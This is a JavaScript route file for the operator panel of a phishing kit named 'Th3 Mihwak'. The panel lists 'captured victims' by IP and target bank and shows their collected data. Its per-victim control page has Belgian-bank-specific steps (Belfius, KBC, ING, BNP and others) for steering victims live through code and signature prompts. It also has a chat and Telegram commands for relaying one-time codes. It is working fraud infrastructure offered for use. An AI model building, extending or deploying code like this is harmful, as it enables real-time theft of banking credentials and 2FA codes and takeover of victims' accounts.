'use strict';
/**
 * routes/hwk.js — pages du panneau (login, dashboard, victimes, visiteurs,
 * utilisateurs, profil, page de contrôle d'un dossier)
 */
const util = require('../lib/util');
const page = require('../lib/page');
const db = require('../lib/db');
const tg = require('../lib/tg');
const urls = require('../lib/urls');
const ui = require('../lib/panel-ui');
const cfg = require('../lib/config');
const { safeJson } = require('./secure');

const logged = (S) => Boolean(S.loggedin && S.id);
const superadmin = (S) => logged(S) && Number(S.role) === 1;

const guard = (req, res, S) => {
  if (logged(S)) return true;
  page.redirect(res, 'index.php');
  return false;
};

/* ── connexion ─────────────────────────────────────────────────── */
async function login(req, res, S) {
  if (logged(S)) return page.redirect(res, 'dashboard.php');
  if (!(await db.getData('users')).length) return page.redirect(res, 'signup.php');

  if (req.method === 'POST') {
    const f = req.body || {};
    const user = await db.findUser(String(f.username || ''));
    if (user && await db.verifyPassword(f.password, user.password)) {
      Object.assign(S, { loggedin: true, name: user.username, id: user.id, role: user.role });
      return page.redirect(res, 'user.php');
    }
    return page.redirect(res, 'index.php?error=1');
  }

  const alert = req.query.success ? '<div class="alert alert-success">Success!</div>'
    : req.query.error ? '<div class="alert alert-danger">Error!</div>' : '';
  page.raw(res, ui.shell(S, {
    title: 'Login',
    body: `<div class="container" style="max-width:500px">
      <div class="text-center mb-4"><img style="max-width:130px;border-radius:100%" src="assets/images/logo.jpg"></div>
      <div class="card"><h3 class="card-header text-center py-3">Th3 Mihwak <span class="badge bg-success">Login</span></h3>
      <div class="card-body">${alert}
        <form method="POST" autocomplete="off">
          <div class="mb-3"><input class="form-control form-control-lg" type="text" name="username" placeholder="Username" required></div>
          <div class="mb-4"><input class="form-control form-control-lg" type="password" name="password" placeholder="Password" required></div>
          <button class="btn btn-lg btn-primary w-100">ENTER</button>
        </form>
      </div></div></div>`,
  }));
}

/* ── création du premier compte ────────────────────────────────── */
async function signup(req, res, S) {
  if ((await db.getData('users')).length) return page.redirect(res, 'index.php');

  if (req.method === 'POST') {
    const f = req.body || {};
    if (!await db.insertUser(String(f.username || ''), String(f.password || ''), 1)) {
      return page.redirect(res, 'signup.php?error=1');
    }
    return page.redirect(res, 'index.php?success=1');
  }

  page.raw(res, ui.shell(S, {
    title: 'Install',
    body: `<div class="container" style="max-width:500px">
      <div class="card"><h3 class="card-header text-center py-3">Th3 Mihwak <span class="badge bg-warning text-dark">Install</span></h3>
      <div class="card-body">
        <form method="POST" autocomplete="off">
          <div class="mb-3"><input class="form-control form-control-lg" type="text" name="username" placeholder="Username" required></div>
          <div class="mb-4"><input class="form-control form-control-lg" type="password" name="password" placeholder="Password" required></div>
          <button class="btn btn-lg btn-primary w-100">CREATE ADMIN</button>
        </form>
      </div></div></div>`,
  }));
}

const logout = (req, res, S) => { Object.assign(S, { loggedin: false, id: null, name: '', role: 0 }); page.redirect(res, 'index.php'); };
/* ── dashboard ─────────────────────────────────────────────────── */
async function dashboard(req, res, S) {
  if (!guard(req, res, S)) return;
  const all = await db.getData('data');
  const vis = await db.getData('visitors');
  const ips = new Set(all.map((r) => r.ip));
  const banks = {};
  all.forEach((r) => { if (r.bnk) banks[r.bnk] = (banks[r.bnk] || 0) + 1; });
  const onlineCount = vis.filter((v) => ui.online(v.last_activity)).length;
  const vmap = Object.fromEntries(vis.map((v) => [v.ip, v]));
  const recent = [...all].sort((a, b) => b.id - a.id).slice(0, 8);

  const stat = (ico, num, label, cls = '') => `<div class="col-6 col-lg-3">
    <div class="stat-card ${cls}"><div class="ico"><i class="fa-solid ${ico}"></i></div>
    <div><div class="num">${num}</div><div class="lbl">${label}</div></div></div></div>`;

  const rows = recent.map((r) => {
    const v = vmap[r.ip];
    const on = v && ui.online(v.last_activity);
    return `<tr>
      <td>${on ? '<span class="badge bg-success">online</span>' : '<span class="badge bg-danger">offline</span>'}</td>
      <td><a href="user.php?ip=${encodeURIComponent(r.ip)}">${util.h(r.ip)}</a></td>
      <td><span class="badge bg-secondary">${util.h(String(r.bnk || '').toUpperCase())}</span></td>
      <td class="small">${ui.results(r.results)}</td>
      <td class="small text-muted">${ui.timeAgo(v && v.last_activity)}</td>
    </tr>`;
  }).join('');

  const bankList = Object.entries(banks).sort((a, b) => b[1] - a[1]).slice(0, 8)
    .map(([n, c]) => `<div class="d-flex justify-content-between border-bottom py-2">
      <span class="fw-bold">${util.h(n.toUpperCase())}</span><span class="badge bg-primary">${c}</span></div>`).join('')
    || '<div class="text-muted small">Aucune donnée</div>';

  page.raw(res, ui.shell(S, {
    title: 'Dashboard', active: 'dashboard',
    body: `<div class="page-head d-flex justify-content-between align-items-center mb-3">
      <div><h1>Overview</h1><div class="sub">Live snapshot of captured victims across every landing</div></div>
      <div class="d-flex gap-2">
        <button id="removeAll" class="btn btn-danger btn-sm"><i class="fa-solid fa-trash me-1"></i>Delete all victims</button>
        <a href="victims.php" class="btn btn-brand btn-sm">Open victims</a>
      </div>
    </div>
    <div class="row g-3 mb-3">
      ${stat('fa-user-secret', ips.size, 'Victims')}
      ${stat('fa-signal', onlineCount, 'Online now', 'ok')}
      ${stat('fa-plug-circle-xmark', Math.max(0, vis.length - onlineCount), 'Offline', 'bad')}
      ${stat('fa-database', all.length, 'Records')}
    </div>
    <div class="row g-3">
      <div class="col-lg-8"><div class="card"><div class="card-header">Recent victims</div>
        <div class="table-responsive"><table class="table table-sm align-middle mb-0">
          <thead><tr><th></th><th>IP</th><th>Bank</th><th>Data</th><th>Last</th></tr></thead>
          <tbody>${rows || '<tr><td colspan="5" class="text-muted">Aucun dossier</td></tr>'}</tbody>
        </table></div></div></div>
      <div class="col-lg-4"><div class="card"><div class="card-header">Top banks</div>
        <div class="card-body">${bankList}</div></div></div>
    </div>
    <script src="assets/js/theme.js"></script>
    <script>
      document.getElementById('removeAll').addEventListener('click', function () {
        if (!confirm('Delete ALL victims and visitors?')) return;
        fetch('removeall.php', { method: 'POST' }).then(function () { location.reload(); });
      });
    </script>`,
  }));
}
/* ── victimes / visiteurs ──────────────────────────────────────── */
async function victims(req, res, S) {
  if (!guard(req, res, S)) return;
  const vis = Object.fromEntries((await db.getData('visitors')).map((v) => [v.ip, v]));
  const all = await db.getData('data');
  const rows = all.map((r) => {
    const v = vis[r.ip];
    const on = v && ui.online(v.last_activity);
    return `<tr>
      <td>${on ? '<span class="badge bg-success">online</span>' : '<span class="badge bg-danger">offline</span>'}</td>
      <td><a href="user.php?ip=${encodeURIComponent(r.ip)}">${util.h(r.ip)}</a></td>
      <td><span class="badge bg-secondary">${util.h(String(r.bnk || '').toUpperCase())}</span></td>
      <td class="small">${ui.results(r.results)}</td>
      <td class="small text-muted">${util.h((v && v.page) || '')} · ${ui.timeAgo(v && v.last_activity)}</td>
      <td><button class="btn btn-sm btn-outline-danger" data-del="${r.id}"><i class="fa-solid fa-trash"></i></button></td>
    </tr>`;
  }).join('');

  page.raw(res, ui.shell(S, {
    title: 'Victims', active: 'victims',
    body: `<div class="page-head mb-3"><h1>Victims</h1><div class="sub">${all.length} dossier(s)</div></div>
    <div class="card"><div class="table-responsive"><table class="table table-sm align-middle mb-0">
      <thead><tr><th></th><th>IP</th><th>Bank</th><th>Data</th><th>Page</th><th></th></tr></thead>
      <tbody>${rows || '<tr><td colspan="6" class="text-muted">Aucun dossier</td></tr>'}</tbody>
    </table></div></div>
    <script>
      document.addEventListener('click', function (e) {
        var b = e.target.closest('[data-del]');
        if (!b || !confirm('Delete this victim?')) return;
        fetch('removerow.php', { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body: 'id=' + b.dataset.del })
          .then(function () { location.reload(); });
      });
    </script>`,
  }));
}

async function visitors(req, res, S) {
  if (!guard(req, res, S)) return;
  const list = await db.getData('visitors');
  const rows = list.map((v) => `<tr>
      <td>${ui.online(v.last_activity) ? '<span class="badge bg-success">online</span>' : '<span class="badge bg-danger">offline</span>'}</td>
      <td>${util.h(v.ip)}</td><td>${util.h(v.page || '')}</td>
      <td class="small text-muted">${ui.timeAgo(v.last_activity)}</td></tr>`).join('');

  page.raw(res, ui.shell(S, {
    title: 'Visitors', active: 'visitors',
    body: `<div class="page-head mb-3"><h1>Visitors</h1><div class="sub">${list.length} visiteur(s)</div></div>
    <div class="card"><div class="table-responsive"><table class="table table-sm align-middle mb-0">
      <thead><tr><th></th><th>IP</th><th>Page</th><th>Last activity</th></tr></thead>
      <tbody>${rows || '<tr><td colspan="4" class="text-muted">Aucun visiteur</td></tr>'}</tbody>
    </table></div></div>`,
  }));
}
/* ── page de contrôle d'un dossier ─────────────────────────────── */
async function user(req, res, S) {
  const ip = util.cleanIp(req.query.ip || '');
  if (!guard(req, res, S)) return;
  if (!ip) return page.redirect(res, 'index.php');
  const rows = await db.getData('data', { ip });
  if (!rows.length) return page.redirect(res, 'index.php');
  const row = rows[0];
  const bnk = String(row.bnk || '').toLowerCase();
  const visitor = (await db.getData('visitors', { ip }) || [])[0] || null;
  const on = visitor && ui.online(visitor.last_activity);
  const codes = safeJson(row.data);
  const flow = urls.flowLink(req, ip, row.token, String(row.lang || 'fr'));

  const codeSteps = bnk === 'belfius' ? { code: 'CODE', m2: 'M2', sign: 'SIGN' }
    : ['bnp', 'argenta', 'fintro'].includes(bnk) ? { m1: 'M1', m2: 'M2' }
      : bnk === 'kbc' ? { m2: 'M2', m3: 'M3', sign: 'SIGN' }
        : bnk === 'beobank' ? { confirmation: 'CONFIRMATION', sign: 'SIGN' }
          : bnk === 'ing' ? { identity: 'IDENTITY', m3: 'M3', sign: 'SIGN' }
            : ['crelan', 'vdk'].includes(bnk) ? { m3: 'M3' }
              : { code: 'CODE', m1: 'M1', m2: 'M2', m3: 'M3', sign: 'SIGN' };

  const buttons = Object.entries(Object.assign({ sign2: 'CODE + N°' }, codeSteps))
    .map(([to, lbl]) => `<button class="btn btn-sm btn-success" data-save-send="${to}"><i class="fa-solid fa-paper-plane me-1"></i> Save &amp; ${lbl}</button>`).join('');

  page.raw(res, ui.shell(S, {
    title: 'Victim — ' + ip,
    head: '<script src="assets/js/theme.js"></script>',
    body: `<div class="container" style="max-width:900px">
      <div class="victim-card card mb-4">
        <div class="card-header d-flex justify-content-between align-items-center py-3">
          <div>
            <span class="fw-bold fs-5">${util.h(ip)}</span>
            <span class="ms-2 badge bg-secondary">${util.h(bnk.toUpperCase())}</span>
            ${row.token ? `<div class="small mt-1"><a class="back-link" href="${util.h(flow)}" target="_blank">open victim flow</a>
              <span class="text-muted">· token ${util.h(row.token)}</span></div>` : ''}
          </div>
          <div id="statusBadge">${on
            ? `<span class="status-pill online">Online &rarr; ${util.h(visitor.page || '')}</span>`
            : `<span class="status-pill offline">Offline &rarr; ${util.h((visitor && visitor.page) || '')}</span>`}</div>
        </div>
        <div class="card-body">
          <div class="section-label">Collected data</div>
          <div class="result-area" id="resultArea">${ui.results(row.results)}</div>
          <div class="section-label mt-4">Panel controls</div>
          <div id="controls">${ui.controls(ip, bnk)}</div>
          <div class="mt-3">
            <span id="removeBtn" class="badge text-bg-danger" data-id="${row.id}" style="cursor:pointer"><i class="fa-solid fa-trash"></i> delete</span>
          </div>
        </div>
      </div>

      <div class="victim-card card mb-4">
        <div class="card-header py-2"><span class="fw-bold"><i class="fa-solid fa-key me-2"></i>Code for the victim's app</span></div>
        <div class="card-body">
          <p class="small text-muted mb-3">Type (or generate) the code, press <b>Save</b>, then send the victim to the step with
            <b>Save &amp; …</b>. The victim types it in the bank app or the card reader.</p>
          <div class="row g-2">
            <div class="col-4"><label class="form-label small mb-1">Code 1</label>
              <div class="input-group input-group-sm"><input class="form-control" id="mcode" autocomplete="off">
                <button class="btn btn-outline-light" type="button" data-gen="mcode"><i class="fa-solid fa-dice"></i></button></div></div>
            <div class="col-4"><label class="form-label small mb-1">Code 2 <span class="text-muted">(optional)</span></label>
              <div class="input-group input-group-sm"><input class="form-control" id="mcode2" autocomplete="off">
                <button class="btn btn-outline-light" type="button" data-gen="mcode2"><i class="fa-solid fa-dice"></i></button></div></div>
            <div class="col-4"><label class="form-label small mb-1">Number <span class="text-muted">(presses)</span></label>
              <div class="input-group input-group-sm"><input class="form-control" id="mnum" maxlength="2" autocomplete="off">
                <button class="btn btn-outline-light" type="button" data-gennum="mnum"><i class="fa-solid fa-dice"></i></button></div></div>
          </div>
          <div class="d-flex flex-wrap align-items-center gap-2 mt-3">
            <button class="btn btn-sm btn-primary" id="saveCodes"><i class="fa-solid fa-floppy-disk me-1"></i> Save codes</button>
            ${buttons}
            <span class="small ms-1" id="codesMsg"></span>
          </div>
        </div>
      </div>

      <div class="victim-card card mb-4">
        <div class="card-header py-2"><span class="fw-bold"><i class="fa-solid fa-comments me-2"></i>Chat</span>
          <span class="small text-muted">— répondre : <code>/chat ${util.h(ip)} texte</code></span></div>
        <div class="card-body" id="chatBox"><span class="text-muted small">chargement…</span></div>
      </div>
    </div>
    <div id="loader" style="display:none;position:fixed;inset:0;background:rgba(0,0,0,.5);z-index:9999"></div>
    <script src="user-client.js"></script>`,
  }));
}
/* ── utilisateurs ──────────────────────────────────────────────── */
async function users(req, res, S) {
  if (!guard(req, res, S)) return;
  if (!superadmin(S)) return page.redirect(res, 'dashboard.php');
  const rows = (await db.getData('users')).map((u) => `<tr>
      <td>${u.id}</td><td>${util.h(u.username)}</td>
      <td>${Number(u.role) === 1 ? '<span class="badge bg-success">admin</span>' : '<span class="badge bg-secondary">user</span>'}</td>
      <td class="small text-muted">${util.h(u.created_at || '')}</td>
      <td class="text-end">
        <a class="btn btn-sm btn-outline-primary" href="edituser.php?id=${u.id}"><i class="fa-solid fa-pen"></i></a>
        <button class="btn btn-sm btn-outline-danger" data-user-del="${u.id}"><i class="fa-solid fa-trash"></i></button>
      </td></tr>`).join('');

  page.raw(res, ui.shell(S, {
    title: 'Users', active: 'users',
    body: `<div class="page-head d-flex justify-content-between align-items-center mb-3">
      <div><h1>Users</h1><div class="sub">Panel operators</div></div>
      <a class="btn btn-brand btn-sm" href="createuser.php">Create</a></div>
    <div class="card"><div class="table-responsive"><table class="table table-sm align-middle mb-0">
      <thead><tr><th>#</th><th>Username</th><th>Role</th><th>Created</th><th></th></tr></thead>
      <tbody>${rows}</tbody></table></div></div>
    <script>
      document.addEventListener('click', function (e) {
        var b = e.target.closest('[data-user-del]');
        if (!b || !confirm('Delete this user?')) return;
        fetch('removeuser.php', { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body: 'id=' + b.dataset.userDel })
          .then(function () { location.reload(); });
      });
    </script>`,
  }));
}

async function userForm(req, res, S, target) {
  if (!guard(req, res, S)) return;
  if (!superadmin(S)) return page.redirect(res, 'dashboard.php');
  const isEdit = Boolean(target);

  if (req.method === 'POST') {
    const f = req.body || {};
    const username = String(f.username || '').trim();
    const password = String(f.password || '');
    const back = isEdit ? 'edituser.php?id=' + target.id : 'createuser.php';
    if (!username) return page.redirect(res, back + '?error=1');
    if (isEdit) {
      const data = { username };
      if (password) data.password = require('bcryptjs').hashSync(password, 10);
      await db.updateData('users', data, { id: target.id });
      return page.redirect(res, back + '?success=1');
    }
    if (!await db.insertUser(username, password, Number(f.role) === 1 ? 1 : 2)) return page.redirect(res, back + '?error=1');
    return page.redirect(res, 'users.php?success=1');
  }

  const alert = req.query.success ? '<div class="alert alert-success">Success!</div>'
    : req.query.error ? '<div class="alert alert-danger">Error!</div>' : '';

  page.raw(res, ui.shell(S, {
    title: isEdit ? 'Edit user' : 'Create user', active: 'users',
    body: `<div class="container" style="max-width:520px"><div class="card">
      <h3 class="card-header text-center py-3">${isEdit ? 'Edit user' : 'Create user'}</h3>
      <div class="card-body">${alert}
        <form method="POST" autocomplete="off">
          <div class="mb-3"><input class="form-control form-control-lg" name="username" placeholder="Username" value="${util.h(isEdit ? target.username : '')}" required></div>
          <div class="mb-3"><input class="form-control form-control-lg" type="password" name="password" placeholder="Password" ${isEdit ? '' : 'required'}></div>
          ${isEdit ? '' : '<div class="mb-4"><select class="form-select" name="role"><option value="2">user</option><option value="1">admin</option></select></div>'}
          <div class="d-flex gap-2"><a class="btn btn-light" href="users.php">Back</a>
            <button class="btn btn-primary flex-grow-1">SAVE</button></div>
        </form></div></div></div>`,
  }));
}

const createuser = (req, res, S) => userForm(req, res, S, null);
const edituser = async (req, res, S) => userForm(req, res, S, await db.getUser(req.query.id));
/* ── profil ────────────────────────────────────────────────────── */
async function profile(req, res, S) {
  if (!guard(req, res, S)) return;
  const id = Number(req.query.id || 0);
  if (!id || id !== Number(S.id)) return page.redirect(res, 'dashboard.php');

  if (req.method === 'POST') {
    const f = req.body || {};
    const username = String(f.username || '').trim();
    const other = await db.findUser(username);
    const back = 'profile.php?id=' + S.id;
    if (other && other.id !== Number(S.id)) return page.redirect(res, back + '&error=1');
    if (!username) return page.redirect(res, back + '&error=1');
    const data = { username };
    if (f.password) data.password = require('bcryptjs').hashSync(String(f.password), 10);
    await db.updateData('users', data, { id: S.id });
    S.name = username;
    return page.redirect(res, back + '&success=1');
  }

  const alert = req.query.success ? '<div class="alert alert-success">Success!</div>'
    : req.query.error ? '<div class="alert alert-danger">Error!</div>' : '';

  page.raw(res, ui.shell(S, {
    title: 'Profile',
    body: `<div class="container" style="max-width:500px"><div class="card">
      <h3 class="card-header text-center py-3">Profile</h3>
      <div class="card-body">${alert}
        <form method="POST" autocomplete="off">
          <div class="mb-3"><input class="form-control form-control-lg" name="username" value="${util.h(S.name || '')}" required></div>
          <div class="mb-4"><input class="form-control form-control-lg" type="password" name="password" placeholder="New password (optional)"></div>
          <button class="btn btn-lg btn-primary w-100">EDIT</button>
        </form></div></div></div>`,
  }));
}

/* ── paramètres Telegram (webhook) ─────────────────────────────── */
async function settings(req, res, S) {
  if (!guard(req, res, S)) return;
  if (!superadmin(S)) return page.redirect(res, 'dashboard.php');
  if (req.query.do) return page.redirect(res, 'settings-action.php?do=' + encodeURIComponent(req.query.do));
  const info = req.query.info || '';

  page.raw(res, ui.shell(S, {
    title: 'Telegram', active: 'users',
    body: `<div class="container" style="max-width:720px"><div class="card">
      <h3 class="card-header py-3">Telegram webhook</h3>
      <div class="card-body">
        ${info ? `<pre class="small bg-dark text-light p-3 rounded">${util.h(info)}</pre>` : ''}
        <p class="small text-muted">Le webhook reçoit les commandes (<code>/list</code>, <code>/panel &lt;ip&gt;</code>,
          <code>/sms &lt;ip&gt; &lt;code&gt;</code>, <code>/to &lt;ip&gt; &lt;étape&gt;</code>…) et les appuis de boutons.
          L'URL publique est lue dans <code>data/public_url.txt</code> ou <code>publicUrl</code> de <code>config.json</code>.</p>
        <div class="d-flex gap-2 flex-wrap">
          <a class="btn btn-primary" href="settings.php?do=set">Set webhook</a>
          <a class="btn btn-outline-light" href="settings.php?do=info">Webhook info</a>
          <a class="btn btn-outline-danger" href="settings.php?do=del">Delete webhook</a>
        </div>
        <div class="small text-muted mt-3">base : <code>${util.h(urls.rootBase(req))}</code></div>
      </div></div></div>`,
  }));
}

module.exports = {
  login, signup, logout, dashboard, victims, visitors, user,
  users, createuser, edituser, profile, settings, guard, logged, superadmin,
};





